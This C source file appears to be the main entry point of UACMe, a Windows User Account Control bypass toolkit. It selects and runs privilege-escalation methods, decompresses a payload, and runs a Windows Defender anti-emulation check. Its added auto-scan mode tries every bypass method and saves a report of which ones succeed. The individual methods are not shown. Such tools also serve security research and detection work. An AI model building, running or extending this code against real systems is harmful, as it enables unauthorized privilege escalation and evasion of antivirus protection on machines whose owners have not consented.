/*******************************************************************************
*
*  (C) COPYRIGHT AUTHORS, 2014 - 2026
*
*  TITLE:       MAIN.C
*
*  VERSION:     3.70
*
*  DATE:        19 May 2026
*
*  Program entry point.
*
* THIS CODE AND INFORMATION IS PROVIDED "AS IS" WITHOUT WARRANTY OF
* ANY KIND, EITHER EXPRESSED OR IMPLIED, INCLUDING BUT NOT LIMITED
* TO THE IMPLIED WARRANTIES OF MERCHANTABILITY AND/OR FITNESS FOR A
* PARTICULAR PURPOSE.
*
*******************************************************************************/
#define OEMRESOURCE
#include "global.h"
#pragma comment(lib, "comctl32.lib")

//Runtime context global variable
PUACMECONTEXT g_ctx;

//Image Base Address global variable
HINSTANCE g_hInstance;

//Automatic scan requested interactively
BOOLEAN g_bAutoScan = FALSE;

static NTSTATUS ucmAutoScan(VOID);

/*
* ucmReadLine
*
* Purpose:
*
* Read one line from the console when the program was started by double click.
*
*/
static BOOLEAN ucmReadLine(
    _Out_writes_(Length) LPWSTR Buffer,
    _In_ ULONG Length
)
{
    DWORD chars = 0, i;
    HANDLE hInput = GetStdHandle(STD_INPUT_HANDLE);

    RtlSecureZeroMemory(Buffer, Length * sizeof(WCHAR));

    if (!ReadConsole(hInput, Buffer, Length - 1, &chars, NULL)) {
        DWORD bytes = 0;
        if (!ReadFile(hInput, Buffer, (Length - 1) * sizeof(WCHAR), &bytes, NULL))
            return FALSE;
        chars = bytes / sizeof(WCHAR);
    }

    for (i = 0; i < chars; i++) {
        if ((Buffer[i] == L'\r') || (Buffer[i] == L'\n')) {
            Buffer[i] = 0;
            break;
        }
    }
    Buffer[chars] = 0;
    return TRUE;
}

static BOOLEAN ucmIsAutoFlag(
    _In_ LPWSTR Text
)
{
    return ((_wcsicmp(Text, L"all") == 0) ||
        (_wcsicmp(Text, L"-a") == 0) ||
        (_wcsicmp(Text, L"--all") == 0) ||
        (_wcsicmp(Text, L"/all") == 0));
}

/*
* ucmInit
*
* Purpose:
*
* Prestart phase with MSE / Windows Defender anti-emulation part.
*
* Note:
*
* supHeapAlloc unavailable during this routine and calls from it.
*
*/
NTSTATUS ucmInit(
    _Inout_ UCM_METHOD *RunMethod,
    _In_reads_or_z_opt_(OptionalParameterLength) LPWSTR OptionalParameter,
    _In_ ULONG OptionalParameterLength
)
{
    UCM_METHOD  Method;
    LPWSTR      optionalParameter = NULL;
    ULONG       optionalParameterLength = 0;

#ifndef _DEBUG
    TOKEN_ELEVATION_TYPE    ElevType;
#endif	

    ULONG bytesIO;
    WCHAR szBuffer[MAX_PATH + 1];

    wdCheckEmulatedVFS();

    ucmConsoleInit();

    bytesIO = 0;
    RtlQueryElevationFlags(&bytesIO);
    if ((bytesIO & DBG_FLAG_ELEVATION_ENABLED) == 0)
        return STATUS_ELEVATION_REQUIRED;

    if (FAILED(CoInitializeEx(NULL, COINIT_APARTMENTTHREADED)))
        return STATUS_INTERNAL_ERROR;

    InitCommonControls();

    if (g_hInstance == NULL) {
        WCHAR szBase[32];
        ULONG_PTR imageBase = 0;
        ULONG i;

        RtlSecureZeroMemory(szBase, sizeof(szBase));
        if (GetEnvironmentVariable(TEXT("UACME_IMAGE_BASE"), szBase, 32) > 0) {
            for (i = 0; szBase[i] != 0; i++) {
                WCHAR c = szBase[i];
                ULONG digit;

                if ((c >= L'0') && (c <= L'9')) digit = (ULONG)(c - L'0');
                else if ((c >= L'a') && (c <= L'f')) digit = (ULONG)(c - L'a') + 10;
                else if ((c >= L'A') && (c <= L'F')) digit = (ULONG)(c - L'A') + 10;
                else continue;

                imageBase = (imageBase << 4) | digit;
            }
        }

        g_hInstance = (imageBase != 0) ? (HINSTANCE)imageBase :
            (HINSTANCE)NtCurrentPeb()->ImageBaseAddress;
    }

    if (*RunMethod == UacMethodInvalid) {

        bytesIO = 0;
        RtlSecureZeroMemory(szBuffer, sizeof(szBuffer));
        GetCommandLineParam(GetCommandLine(), 1, szBuffer, MAX_PATH, &bytesIO);
        if (bytesIO == 0) {
            ucmConsolePrint(TEXT("[?] No arguments. Enter method number or 'all':"));
            if (!ucmReadLine(szBuffer, MAX_PATH))
                return STATUS_INVALID_PARAMETER;

            if (ucmIsAutoFlag(szBuffer)) {
                g_bAutoScan = TRUE;
                *RunMethod = UacMethodInvalid;
                return STATUS_SUCCESS;
            }

            Method = (UCM_METHOD)_strtoul(szBuffer);
            *RunMethod = Method;
        }
        else {
            if (ucmIsAutoFlag(szBuffer)) {
                g_bAutoScan = TRUE;
                *RunMethod = UacMethodInvalid;
                return STATUS_SUCCESS;
            }
            Method = (UCM_METHOD)_strtoul(szBuffer);
            *RunMethod = Method;
        }

    }
    else {
        Method = *RunMethod;
    }

#ifndef _DEBUG
    if (Method == UacMethodTest)
        return STATUS_INVALID_PARAMETER;
#endif
    if (Method >= UacMethodMax)
        return STATUS_INVALID_PARAMETER;

#ifndef _DEBUG
    ElevType = TokenElevationTypeDefault;
    if (supGetElevationType(&ElevType)) {
        if (ElevType != TokenElevationTypeLimited) {
            return STATUS_NOT_SUPPORTED;
        }
    }
    else {
        return STATUS_INTERNAL_ERROR;
    }
#endif

    //
    // Process optional parameter.
    //
    if ((OptionalParameter == NULL) || (OptionalParameterLength == 0)) {

        RtlSecureZeroMemory(&szBuffer, sizeof(szBuffer));
        bytesIO = 0;
        GetCommandLineParam(GetCommandLine(), 2, szBuffer, MAX_PATH, &bytesIO);
        if (bytesIO > 0) {
            optionalParameter = (LPWSTR)&szBuffer;
            optionalParameterLength = bytesIO;
        }

    }
    else {
        optionalParameter = OptionalParameter;
        optionalParameterLength = OptionalParameterLength;
    }

    g_ctx = (PUACMECONTEXT)supCreateUacmeContext(Method,
        optionalParameter,
        optionalParameterLength,
        supEncodePointer(DecompressPayload));

    if (g_ctx == NULL)
        return STATUS_FATAL_APP_EXIT;

    return STATUS_SUCCESS;
}

/*
* ucmMain
*
* Purpose:
*
* Program entry point.
*
*/
NTSTATUS WINAPI ucmMain(
    _In_ UCM_METHOD Method,
    _In_reads_or_z_opt_(OptionalParameterLength) LPWSTR OptionalParameter,
    _In_ ULONG OptionalParameterLength
)
{
    NTSTATUS Status;
    UCM_METHOD method = Method;

    Status = ucmInit(&method,
        OptionalParameter,
        OptionalParameterLength);

    ucmConsolePrintStatus(TEXT("[*] ucmInit"), Status);

    if (g_bAutoScan) {
        g_bAutoScan = FALSE;
        return ucmAutoScan();
    }

    if (!NT_SUCCESS(Status))
        return Status;

    return MethodsManagerCall(method);
}

/*
* ucmAutoWriteString
*
* Purpose:
*
* Append a Unicode string to the auto-scan report file.
*
*/
static VOID ucmAutoWriteString(
    _In_ HANDLE hFile,
    _In_ LPCWSTR Text
)
{
    ULONG bytesIO = 0;

    if (hFile != INVALID_HANDLE_VALUE)
        WriteFile(hFile, Text, (ULONG)(wcslen(Text) * sizeof(WCHAR)), &bytesIO, NULL);
}

/*
* ucmAutoRequested
*
* Purpose:
*
* Check command line for auto-scan switch: all, -a, --all or /all.
*
*/
static BOOLEAN ucmAutoRequested(VOID)
{
    WCHAR szBuffer[MAX_PATH + 1];
    ULONG bytesIO = 0;

    RtlSecureZeroMemory(szBuffer, sizeof(szBuffer));
    GetCommandLineParam(GetCommandLine(), 1, szBuffer, MAX_PATH, &bytesIO);
    if (bytesIO == 0)
        return FALSE;

    return ucmIsAutoFlag(szBuffer);
}

/*
* ucmAutoScan
*
* Purpose:
*
* Run every method in the dispatch table and save a report next to the
* executable (uacme-results.txt) listing every method that succeeded.
*
*/
static NTSTATUS ucmAutoScan(VOID)
{
    WCHAR szPath[MAX_PATH + 1], szLine[MAX_PATH + 1], *pszSlash;
    HANDLE hFile;
    ULONG method, tested = 0, succeeded = 0;
    NTSTATUS status;

    RtlSecureZeroMemory(szPath, sizeof(szPath));
    GetModuleFileName(NULL, szPath, MAX_PATH);

    pszSlash = wcsrchr(szPath, L'\\');
    if (pszSlash != NULL) {
        pszSlash[1] = 0;
        wcscat(szPath, L"uacme-results.txt");
    }
    else {
        wcscpy(szPath, L"uacme-results.txt");
    }

    hFile = CreateFile(szPath, GENERIC_WRITE, FILE_SHARE_READ, NULL,
        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
        return STATUS_ACCESS_DENIED;

    ucmAutoWriteString(hFile, L"UACMe automatic method scan\r\n");
    ucmAutoWriteString(hFile, L"============================\r\n");

    for (method = UacMethodTest + 1; method < UacMethodMax; method++) {
        status = ucmMain((UCM_METHOD)method, NULL, 0);
        tested++;

        if (NT_SUCCESS(status)) {
            wsprintf(szLine, L"[+] Method %u: WORKS (0x%08X)\r\n", method, status);
            succeeded++;
            ucmConsolePrintText(L"[AUTO] SUCCESS", szLine);
        }
        else {
            wsprintf(szLine, L"[-] Method %u: failed 0x%08X\r\n", method, status);
        }
        ucmAutoWriteString(hFile, szLine);
    }

    wsprintf(szLine, L"\r\nTested: %u, succeeded: %u\r\n", tested, succeeded);
    ucmAutoWriteString(hFile, szLine);
    CloseHandle(hFile);

    return STATUS_SUCCESS;
}

/*
* main
*
* Purpose:
*
* Program entry point.
*
*/
#pragma comment(linker, "/ENTRY:main")
VOID __cdecl main()
{
    if (ucmAutoRequested()) {
        NTSTATUS status = ucmAutoScan();
#ifdef _UCM_CONSOLE
        ucmConsolePrintValueUlong(TEXT("[+] ucmAutoScan"), status, TRUE);
        ucmConsoleRelease();
#endif
        ExitProcess(status);
    }

#ifdef _UCM_CONSOLE
    ULONG result;
    result = StubInit(ucmMain);
    ucmConsolePrintValueUlong(TEXT("[+] ucmMain"), result, TRUE);
    ucmConsolePrint(TEXT("[+] Press Enter to exit..."));
    {
        WCHAR szPause[8];
        ucmReadLine(szPause, 8);
    }
    ucmConsoleRelease();
    ExitProcess(result);
#else
    ExitProcess(StubInit(ucmMain));
#endif
}
